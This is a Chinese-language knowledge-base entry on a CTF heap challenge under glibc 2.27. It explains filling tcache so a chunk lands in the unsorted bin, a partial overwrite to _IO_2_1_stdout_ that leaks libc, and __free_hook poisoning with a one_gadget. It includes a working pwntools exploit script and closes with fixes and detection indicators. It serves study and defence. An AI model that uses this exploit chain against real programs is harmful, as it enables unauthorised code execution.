---
id: binary-pwn-heap-glibc227-realloc-menu-tcache-fill-unsorted-stdout-partial-overwrite-freehook-onegadget
title: glibc 2.27 菜单堆题：重复 free 填满 tcache 后进 unsorted，fd 低 2 字节部分覆写 _IO_2_1_stdout_（1/16 爆破）泄 libc，再毒化 free_hook 打 one_gadget
type: scenario
domain: binary
path: binary/pwn/heap
technique: glibc227-realloc-menu-tcache-fill-unsorted-stdout-partial-overwrite-freehook-onegadget
tags:
- pwn
- heap
- glibc-2.27
- tcache
- unsorted-bin
- stdout
- partial-overwrite
- bruteforce
- free-hook
- one-gadget
- uaf
- realloc
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: verifier-V1271
  verified_at: '2026-12-14T20:30:31+08:00'
  notes: 已对照原文与全部 4 张图核对；libc-2.27、重复 free 填满 tcache 后 unsorted、fd 低 2 字节部分覆写 _IO_2_1_stdout_（图02 标注 0xfbad1887/置0）、泄露换算 0x3eb780、free_hook 改 one_gadget 0x4f322 与完整 EXP 均与原文一致，图04 证实拿 shell 与 flag 回显；未复跑 EXP。glibc 2.27 为题目环境版本，非受影响版本，未设 affected_versions。与 glibc227-tcache-counts-force-unsorted 卡入口与泄露路径不同，非同一链
url: /docs/binary/pwn/heap/binary-pwn-heap-glibc227-realloc-menu-tcache-fill-unsorted-stdout-partial-overwrite-freehook-onegadget/
draft: false
kb_aliases:
- realloc 菜单堆题
- tcache 填满强制 unsorted
- unsorted fd 部分覆写 stdout
- _IO_2_1_stdout_ 1/16 爆破
- free_hook one_gadget
---

## 一句话结论

在 glibc 2.27 的 malloc/calloc/realloc/free 菜单题中（free 不清指针、realloc(0) 等价 free），把同一 0x100 块重复 free 7 次填满 tcache，第 8 次释放落入 unsorted bin；再把该块 fd 的低 2 字节部分覆写为 `_IO_2_1_stdout_` 的地址（低 12 位确定，1/16 概率命中），随后分配把 stdout 结构体当块返回，写入 `0xfbad1887` 并清零读指针触发越界输出泄露 libc；最后 tcache 毒化 `__free_hook` 为 one_gadget，free 触发 shell。

## 原理

- **菜单原语**：程序提供 malloc/calloc/realloc/free 四类调用，三个返回指针存放在 .bss；`free` 后不清空指针，形成 UAF。`realloc` 有四条边界语义：`realloc(0)` 等价 free（返回 NULL）、缩小等价 edit、增大等价 extend（必要时新块+拷贝+释放旧块）、`ptr=NULL` 等价 add。即使题目看似缺 add/free，也能用 realloc 拼出全部原语。
- **tcache 填满强制进 unsorted**：glibc 2.27 每个 tcache bin 最多 7 块，且没有 key 字段、不检查 double free。对同一 0x100 块连续 free 7 次即可把 tcache 填满且链上全是同一地址；第 8 次释放时 tcache 已满，块进入 unsorted bin，`fd/bk = main_arena+96`。
- **fd 低 2 字节部分覆写**：main_arena 与 `_IO_2_1_stdout_` 都位于 libc 数据段，高字节相同；libc 页内偏移的低 12 位固定，因此只需把 fd 的低 2 字节改成 stdout 的低 2 字节，命中概率 1/16（第 13–16 位随机，失败则重连）。
- **为什么能分配到 stdout**：被篡改 fd 的块参与后续分配链后，malloc 沿链把 `_IO_2_1_stdout_` 当作可返回块；向该地址写入 `p64(0xfbad1887) + p64(0)*3 + b'\0'`：`_flags` 置为 0xfbad1887（绕过 FILE 状态检查）、`_IO_read_ptr/_read_end/_read_base` 清零、`_IO_write_base` 最低字节置 0，使 `[write_base, write_ptr)` 变成指向 libc 的输出窗口。后续菜单 `puts/printf` 触发 stdout flush，就把这段 libc 内存打印出来。
- **泄露换算**：从输出中取 6 字节 libc 指针，减去对应符号偏移（原文 0x3eb780）得到 libc 基址（截图 libc.address=0x7f03862f9000）。
- **收尾**：在可控块内伪造 0x110 块头（`p64(0x111)`）与 `fd=__free_hook`，借 realloc 缩小/切分把假块挂进 tcache，两次分配分别拿到假块与 `__free_hook`，写入 one_gadget（原文 0x4f322，约束 `[rsp+0x40] == NULL`），最后 free 触发。
- 原文程序保护全开（Full RELRO/Canary/NX/PIE），泄露与写 hook 均不依赖 GOT 改写。

## 触发条件

- 目标为 glibc 2.27（tcache 无 key 检查、无 double-free 检测）；2.29+ 需改用其他重叠/dup 方式。
- 程序暴露 malloc/calloc/realloc/free，且 free 后不清指针（或 realloc 返回 NULL 时未回写指针），存在 UAF。
- 无 show/读接口，只能靠 stdout 部分覆写泄露 libc。
- 已知 libc 版本与符号偏移，可接受 1/16 概率爆破。

## 利用步骤

1. 探测菜单与指针行为：free 后仍能用 realloc 读写同一块，确认 UAF；确认 realloc 的四种边界语义。
2. 铺 0x70/0x100/0xe0 三块并释放；重新申请 0x100 块后连续 free 7 次填满 tcache，再释放一次使其进入 unsorted bin。
3. 借 realloc 增长/写入，在目标块附近构造伪造块头与 fd 低 2 字节（原文 payload 为 0x78 字节 0 + `p64(0x41)` + `b'\x60\x57'`，偏移与数值随题目布局和 libc 偏移调整），命中后 malloc 返回 stdout。
4. 写 `p64(0xfbad1887) + p64(0)*3 + b'\0'`，触发菜单输出，读回 libc 指针并减偏移得基址。
5. 伪造 0x110 块（`p64(0x111)` + `p64(__free_hook)`）毒化 tcache，分配拿到 `__free_hook` 写入 one_gadget。
6. free 触发 `__free_hook`，拿 shell；1/16 爆破失败时重连重试。

## PoC

原文 EXP 核心（省略 pwntools 样板；`add(x,size,data)` 中 x=1/2/3 对应 malloc/calloc/realloc，`delete('r')` 释放 realloc 指针）：

```python
def pwn():
    add(3, 0x70, 'AAAA');  add(3, 0, '')
    add(3, 0x100, 'BBBB'); add(3, 0, '')
    add(3, 0xe0, 'CCCC');  add(3, 0, '')
    add(3, 0x100, 'FFFF')

    for i in range(7):
        delete('r')              # 同一 0x100 块重复 free，填满 tcache

    add(3, 0, '')                # 第 8 次释放 -> unsorted bin
    add(3, 0x70, 'AAAA')
    add(3, 0x180, chr(0)*0x78 + p64(0x41) + '\x60\x57')  # 伪造块头 + fd 低 2 字节
    add(3, 0, '')
    add(3, 0x100, 'AAAA')
    add(3, 0, '')

    add(1, 0x100, p64(0xfbad1887) + p64(0)*3 + "\0")     # 分配命中 stdout 并改写 FILE

    s.ru(p64(0xffffffffffffffff)); s.r(8)
    libc.address = u64(s.r(6) + "\0\0") - 0x3eb780       # 从输出窗口泄 libc
    free_hook = libc.sym["__free_hook"]
    one_shot  = libc.address + 0x4f322

    add(3, 0x180, chr(0)*0x78 + p64(0x111) + p64(free_hook))  # 伪造 0x110 块指向 free_hook
    add(3, 0, '')
    add(3, 0x30, 'DDDD')
    add(3, 0, '')
    add(3, 0x30, p64(one_shot))                          # __free_hook = one_gadget
    delete('r')
```

## 变体与关联

- 变体（2.23 无 tcache）：用 fastbin dup 与 unsorted 重叠把 main_arena 指针写进 fd，再部分覆写 stdout-0x43 泄露，见 [[binary-pwn-heap-no-show-fastbin-unsorted-overlap-stdout-bruteforce-malloc-hook]]、[[binary-pwn-heap-uaf-unsorted-split-mainarena-fastbin-fd-stdout-malloc-hook]]。
- 变体（有 show）：直接读 unsorted 块 fd 减 main_arena 偏移，见 [[binary-pwn-heap-realloc-size0-free-tcache-dup-freehook]]。
- 变体（2.31+）：FILE vtable 校验更严，需改 stdout 字段或走 FSOP/House of Apple，见 [[binary-pwn-heap-stdout-partial-overwrite-libc-leak]]。
- 关联：[[binary-pwn-heap-glibc227-tcache-counts-force-unsorted-leak-freehook-onegadget]]（同 2.27 强制 unsorted 泄 libc 的另一入口：覆写 tcache counts）。
- 边界：2.29+ tcache 引入 key，同一块连续 free 会被检出；2.34+ 移除 `__free_hook`；1/16 爆破失败需重连；伪造块偏移与 fd 低 2 字节依赖具体 libc 与堆布局。

## 检测与防御

- 修复：free 后置空指针，realloc 返回值必须回写；对 size 做上下限与对齐校验；不向用户打印内部结构/指针。
- 加固：升级 glibc ≥2.29（tcache key）与 ≥2.34（移除 `__free_hook`）；开启 tcache double-free 检测与 FILE 结构加固。
- 检测：tcache 链中出现同一地址重复；`_IO_2_1_stdout_` 的 `_flags` 被改为 `0xfbad18xx`/`0xfbad28xx` 且读指针被清零；程序输出流中突然出现 libc 指针。
